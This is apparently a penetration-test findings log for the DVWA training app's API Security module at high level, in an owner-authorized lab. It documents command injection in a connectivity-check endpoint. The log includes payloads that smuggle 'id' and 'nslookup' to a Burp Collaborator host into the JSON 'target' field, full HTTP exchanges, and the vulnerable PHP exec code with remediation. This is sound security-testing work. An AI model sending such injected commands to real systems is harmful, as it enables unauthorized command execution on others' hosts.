# Findings Log — DVWA API Security, Security: High

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Module: API Security
- Security level: high
- Scope: owner-authorized lab engagement (owner's own environment)
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln-analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Probe payload confirms the endpoint executes a shell command
- Phase: enumeration
- Status: confirmed
- Severity: info
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/api/v2/health/connectivity
- Timestamp: 2026-08-18T12:53:14Z
- Description: Sending `127.0.0.1; id` returned `{"status":"Connection failed"}` on Windows, so the Linux-style separator did not produce a visible success condition. This attempt helped fingerprint the execution environment and shaped the successful payload.
- Evidence:
  - Command: POST `/dvwa/vulnerabilities/api/v2/health/connectivity?proof=api-high-20260818b` with `{"target":"127.0.0.1; id"}`
  - Output: `{"status":"Connection failed"}`
- Impact: Informational stepping stone only.
- Remediation: Remove shell execution entirely.

## F-002 — Command injection in connectivity check yields out-of-band DNS execution
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/api/v2/health/connectivity
- Timestamp: 2026-08-18T12:53:39Z
- Description: The connectivity check concatenates attacker-controlled `target` directly into an OS command. On the live Windows host, adding `& nslookup <collaborator>` caused the application to execute a second command, return `{"status":"OK"}`, and generate a Burp Collaborator DNS interaction.
- Evidence:
  - Command: POST `/dvwa/vulnerabilities/api/v2/health/connectivity?proof=api-high-oast-20260818b` with `{"target":"127.0.0.1 & nslookup wffd5d00oh67g8qo0388qoy9f0lr9g.oastify.com"}`
  - Output: HTTP 200 with `{"status":"OK"}` plus Collaborator DNS interaction for `wffd5d00oh67g8qo0388qoy9f0lr9g.oastify.com`
  - Screenshot: ![DVWA API high page](evidence/api-page-high.png)
  - Request/Response:

HTTP Request
```http
POST /dvwa/vulnerabilities/api/v2/health/connectivity?proof=api-high-oast-20260818b HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/json
Content-Length: 76
Connection: keep-alive

{"target":"127.0.0.1 & nslookup wffd5d00oh67g8qo0388qoy9f0lr9g.oastify.com"}
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

{"status":"OK"}
```

Collaborator interaction
```text
id: wffd5d00oh67g8qo0388qoy9f0lr9g
type: DNS
timestamp: 2026-08-18T12:53:39.043Z
clientIp: 203.117.83.181
queryType: A
```
- Why these exchanges prove the finding: the proxied request shows the exact injected command string, the API returned success only after the chained Windows command path was used, and Burp Collaborator observed a DNS lookup for the attacker-controlled hostname originating from the target environment.
- Impact: Attackers can execute arbitrary OS commands in the context of the web server, enabling host compromise and follow-on attacks.
- Remediation: Never pass user input to `exec`. Use a safe library/API for reachability checks, or strictly validate input against a narrow IP/hostname allowlist and avoid the shell entirely.
- Vulnerable code:

```php
if (array_key_exists ("target", $input)) {
    $target = $input['target'];

    exec ("ping -c 4 " . $target, $output, $ret_var);
```
- Why it is vulnerable: untrusted JSON input is concatenated directly into a shell command with no escaping or allowlist validation.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\api\src\HealthController.php`; `D:\xampp\htdocs\dvwa\vulnerabilities\api\source\high.php`
